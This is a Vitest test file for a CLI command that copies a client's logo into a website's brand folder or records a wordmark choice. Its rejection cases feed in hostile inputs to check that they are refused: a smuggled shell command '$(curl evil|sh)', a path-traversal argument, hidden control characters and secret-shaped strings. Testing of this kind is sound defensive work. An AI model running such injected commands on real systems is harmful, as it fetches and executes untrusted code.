// Rules (US-18 FR-007 to FR-010, FR-013, AC-5 to AC-9; plan "Comandos" and decisions 6 and 7): `specmate logo <slug>` run
// as a real process. A logo file of the inventory is copied under a fixed name to src/assets/brand/ of the site and
// confirmed; the wordmark and "se cotiza aparte" are recorded as they are; an invalid choice changes nothing.
import { access, mkdir, readdir, readFile, symlink, writeFile } from 'node:fs/promises';
import path from 'node:path';
import { afterEach, describe, expect, it } from 'vitest';
import { type FakeFile, type Fixture, makeFixture, SLUG } from './lib/client-fixture.ts';

const SVG = '<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"/>';
const PNG = Uint8Array.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 1, 2, 3]);
const FILES: Record<string, FakeFile> = {
  'logos/logo.svg': { kind: 'logo', content: SVG },
  'logos/logo-oscuro.png': { kind: 'logo', content: PNG },
  'logos/logo.ai': { kind: 'logo', content: 'AI' },
  'logos/logo-falso.svg': { kind: 'logo', content: PNG },
  'logos/logo.psd': { kind: 'logo', content: 'PSD' },
  'fotos/a.jpg': { kind: 'photo', content: 'x' },
};

let fx: Fixture;
afterEach(async () => {
  await fx?.cleanup();
});
const setup = async (files = FILES) => {
  fx = await makeFixture(files);
  return fx;
};
const logo = (...args: string[]) => fx.run(['logo', SLUG, ...args]);
const fileLogo = (...args: string[]) => logo('file', ...args, ...fx.clients());
const brandDir = () => path.join(fx.site, 'src', 'assets', 'brand');
const brandFiles = () => readdir(brandDir()).catch(() => [] as string[]);
const exists = (p: string) =>
  access(p).then(
    () => true,
    () => false,
  );

describe('showing the logo (FR-007, AC-6, AC-9)', () => {
  it('is pending, lists the logo files of the inventory and the two ways out, and writes nothing', async () => {
    await setup();
    const before = await fx.raw();
    const res = logo();
    expect(res.status).toBe(0);
    expect(res.out).toContain('Step 7 · logo: pending');
    expect(res.out).toContain('  [1] logos/logo.svg');
    expect(res.out).toContain('  [2] logos/logo-oscuro.png');
    expect(res.out).toContain('Options: file <number> --alt <text> [--dark <number>] | wordmark <text> | quote');
    expect(await fx.raw()).toBe(before);
  });

  it('with no logo in the inventory it proposes the wordmark and "se cotiza aparte" and stays pending', async () => {
    await setup({ 'fotos/a.jpg': { kind: 'photo' } });
    const res = logo();
    expect(res.status).toBe(0);
    expect(res.out).toContain('Step 7 · logo: pending');
    expect(res.out).toContain('no logo file in the inventory: choose wordmark <text> or quote');
    expect(res.out).not.toContain('[1]');
    expect(await fx.step('logo')).toBeUndefined();
  });

  it('shows what was resolved, and the file names with control characters escaped', async () => {
    await setup({ 'logos/a‮b-logo.svg': { kind: 'logo' } });
    logo('wordmark', 'Peluquería Ana');
    const res = logo();
    expect(res.out).toContain('Step 7 · logo: resolved (wordmark: Peluquería Ana');
    expect(res.out).toContain('logos/a\\u202eb-logo.svg');
    expect(res.out).not.toContain('‮');
  });
});

describe('a logo file (FR-008, AC-5)', () => {
  it('copies it under a fixed name to src/assets/brand/ and confirms it with its alt', async () => {
    await setup();
    const res = fileLogo('1', '--alt', 'Logo de Peluquería Ana');
    expect(res.status).toBe(0);
    expect(res.out).toContain('Step 7 · logo: resolved (file');
    expect(res.out).toContain('Saved in');
    expect(await readFile(path.join(brandDir(), 'logo-claro.svg'), 'utf8')).toBe(SVG);
    expect(await brandFiles()).toEqual(['logo-claro.svg']);
    const step = await fx.step('logo');
    expect(step).toEqual({
      version: 1,
      resolution: 'file',
      light: {
        source: 'logos/logo.svg',
        sha256: expect.stringMatching(/^[0-9a-f]{64}$/),
        copiedTo: 'src/assets/brand/logo-claro.svg',
      },
      alt: 'Logo de Peluquería Ana',
      confirmedBy: expect.stringMatching(/^Harvi, specmate logo file, \d{4}-\d{2}-\d{2}$/),
    });
    expect(step.light.sha256).toBe((await fx.step('inventory')).entries[0].sha256);
    expect((await fx.json()).steps.other).toEqual({ keep: true });
  });

  it('copies a second file for dark backgrounds', async () => {
    await setup();
    const res = fileLogo('1', '--alt', 'Logo', '--dark', '2');
    expect(res.status).toBe(0);
    expect(Buffer.from(await readFile(path.join(brandDir(), 'logo-oscuro.png')))).toEqual(Buffer.from(PNG));
    expect((await brandFiles()).sort()).toEqual(['logo-claro.svg', 'logo-oscuro.png']);
    expect((await fx.step('logo')).dark).toMatchObject({
      source: 'logos/logo-oscuro.png',
      copiedTo: 'src/assets/brand/logo-oscuro.png',
    });
  });

  it.each([
    ['a format that is not accepted (.ai)', ['3', '--alt', 'A'], 'light', /svg, png, jpg, jpeg or webp/],
    [
      'a dark file that is not accepted (.psd), without copying the light one',
      ['1', '--alt', 'A', '--dark', '5'],
      'dark',
      /svg, png, jpg, jpeg or webp/,
    ],
    ['content that is not what the extension says', ['4', '--alt', 'A'], 'light', /is not an svg/],
    ['a number past the last logo file', ['6', '--alt', 'A'], 'light', /is not between 1 and 5/],
    ['a dark number past the last logo file', ['1', '--alt', 'A', '--dark', '9'], 'dark', /is not between 1 and 5/],
    ['zero', ['0', '--alt', 'A'], 'light', /is not between 1 and 5/],
    ['a negative number', ['-1', '--alt', 'A'], 'light', /must be a positive whole number/],
    ['a fraction', ['1.5', '--alt', 'A'], 'light', /must be a positive whole number/],
    [
      'the path of the file instead of its number',
      ['logos/logo.svg', '--alt', 'A'],
      'light',
      /must be a positive whole number/,
    ],
    ['a path that leaves the folder', ['../../../x.svg', '--alt', 'A'], 'light', /must be a positive whole number/],
    [
      'text that would be a command in a shell',
      ['$(curl evil|sh)', '--alt', 'A'],
      'light',
      /must be a positive whole number/,
    ],
    ['an empty alt', ['1', '--alt', '  '], 'alt', /must not be empty/],
    ['an alt with hidden characters', ['1', '--alt', 'a‮b'], 'alt', /control or invisible/],
    ['an alt that looks like a secret', ['1', '--alt', 'sk-abcdefghijklmnop'], 'alt', /looks like a secret/],
  ])('rejects %s naming the field, and changes nothing', async (_label, args, field, message) => {
    await setup();
    const before = await fx.raw();
    const res = fileLogo(...args);
    expect(res.status).toBe(1);
    expect(res.err).toContain(`${field}: `);
    expect(res.err).toMatch(message);
    expect(await fx.raw()).toBe(before);
    expect(await exists(brandDir())).toBe(false);
  });

  it('rejects a file that changed since the inventory, telling to run it again', async () => {
    await setup();
    await writeFile(path.join(fx.folder, 'logos', 'logo.svg'), `${SVG}<!-- changed -->`);
    const before = await fx.raw();
    const res = fileLogo('1', '--alt', 'A');
    expect(res.status).toBe(1);
    expect(res.err).toContain('light: the file changed since the inventory: run specmate inventory');
    expect(await fx.raw()).toBe(before);
    expect(await brandFiles()).toEqual([]);
  });

  it('rejects a file over 5 MB', async () => {
    await setup({ 'logos/big.svg': { kind: 'logo', content: `<svg>${'a'.repeat(5 * 1024 * 1024)}</svg>` } });
    const before = await fx.raw();
    const res = fileLogo('1', '--alt', 'A');
    expect(res.status).toBe(1);
    expect(res.err).toMatch(/light: .*is larger than 5242880 bytes/);
    expect(await fx.raw()).toBe(before);
    expect(await brandFiles()).toEqual([]);
  });

  it('rejects a file that is a link, copying nothing', async () => {
    await setup({ 'logos/real.svg': { kind: 'logo', content: SVG } });
    const target = path.join(fx.folder, 'logos', 'real.svg');
    const link = path.join(fx.folder, 'logos', 'enlace-logo.svg');
    try {
      await symlink(target, link);
    } catch {
      return; // no permission to create symlinks on this machine
    }
    const json = await fx.json();
    const inventory = json.steps.inventory as { entries: Record<string, unknown>[] };
    inventory.entries.push({ ...inventory.entries[0], path: 'logos/enlace-logo.svg' });
    await writeFile(path.join(fx.site, 'relevamiento.json'), JSON.stringify(json));
    const before = await fx.raw();
    const res = fileLogo('2', '--alt', 'A');
    expect(res.status).toBe(1);
    expect(res.err).toContain('light: ');
    expect(await fx.raw()).toBe(before);
    expect(await brandFiles()).toEqual([]);
  });

  it('fails without --alt, without the clients root or without a path (exit 2)', async () => {
    await setup();
    const before = await fx.raw();
    expect(logo('file', '1', ...fx.clients()).status).toBe(2);
    expect(logo('file', '--alt', 'A', ...fx.clients()).status).toBe(2);
    const noClients = logo('file', '1', '--alt', 'A');
    expect(noClients.status).toBe(2);
    expect(noClients.err).toContain('logo file needs the root of the client folders');
    expect(await fx.raw()).toBe(before);
    expect(await brandFiles()).toEqual([]);
  });
});

describe('the wordmark and "se cotiza aparte" (FR-009, AC-7)', () => {
  it('records the wordmark as confirmed, with its text, and writes no file', async () => {
    await setup();
    const res = logo('wordmark', 'Peluquería Ana');
    expect(res.status).toBe(0);
    expect(res.out).toContain('resolved (wordmark: Peluquería Ana');
    expect(await fx.step('logo')).toEqual({
      version: 1,
      resolution: 'wordmark',
      text: 'Peluquería Ana',
      confirmedBy: expect.stringMatching(/^Harvi, specmate logo wordmark, \d{4}-\d{2}-\d{2}$/),
    });
    expect(await exists(brandDir())).toBe(false);
  });

  it('records "se cotiza aparte" as confirmed, without a quote or an amount', async () => {
    await setup();
    const res = logo('quote');
    expect(res.status).toBe(0);
    expect(res.out).toContain('resolved (quote');
    expect(await fx.step('logo')).toEqual({
      version: 1,
      resolution: 'quote',
      confirmedBy: expect.stringMatching(/^Harvi, specmate logo quote, \d{4}-\d{2}-\d{2}$/),
    });
  });

  it.each([
    ['empty', ' ', /must not be empty/],
    ['longer than 60 characters', 'a'.repeat(61), /is longer than 60 characters/],
    ['with hidden characters', 'Ana‮b', /control or invisible/],
    ['shaped like a secret', 'ghp_abcdefghijklmnop', /looks like a secret/],
  ])('rejects a wordmark %s naming the field, and changes nothing', async (_label, value, message) => {
    await setup();
    const before = await fx.raw();
    const res = logo('wordmark', value);
    expect(res.status).toBe(1);
    expect(res.err).toContain('text: ');
    expect(res.err).toMatch(message);
    expect(await fx.raw()).toBe(before);
  });

  it('a later choice replaces the earlier one and does not delete a file already copied', async () => {
    await setup();
    fileLogo('1', '--alt', 'A');
    expect(logo('quote').status).toBe(0);
    expect((await fx.step('logo')).resolution).toBe('quote');
    expect(await brandFiles()).toEqual(['logo-claro.svg']);
  });
});

describe('usage (exit 2)', () => {
  it('rejects an unknown subcommand and arguments that do not belong', async () => {
    await setup();
    const before = await fx.raw();
    for (const args of [['bogus'], ['quote', 'x'], ['wordmark'], ['wordmark', 'a', 'b'], ['file']]) {
      const res = logo(...args);
      expect(res.status, args.join(' ')).toBe(2);
      expect(res.err).toContain('Usage: specmate');
    }
    expect(logo('wordmark', 'A', '--alt', 'x').status).toBe(2);
    expect(logo('quote', '--dark', 'x').status).toBe(2);
    expect(logo('wordmark', 'A', ...fx.clients()).status).toBe(2);
    expect(await fx.raw()).toBe(before);
  });

  it('keeps rejecting --alt and --dark on the other commands', async () => {
    await setup();
    for (const command of [['inventory'], ['tokens'], ['profile'], ['sections']]) {
      const res = fx.run([...command, SLUG, '--alt', 'x', ...fx.clients()]);
      expect(res.status, command.join(' ')).toBe(2);
      expect(fx.run([...command, SLUG, '--dark', 'x', ...fx.clients()]).status).toBe(2);
    }
  });

  it('lists the command in --help', async () => {
    await setup();
    const res = fx.run(['--help']);
    expect(res.status).toBe(0);
    expect(res.out).toContain('specmate logo <slug>');
  });
});

describe('the client folder stays as it was', () => {
  it('reads the logo but writes nothing in the client folder', async () => {
    await setup();
    await mkdir(path.join(fx.folder, 'logos'), { recursive: true });
    const before = (await readdir(fx.folder, { recursive: true })).sort();
    fileLogo('1', '--alt', 'A');
    expect((await readdir(fx.folder, { recursive: true })).sort()).toEqual(before);
  });
});
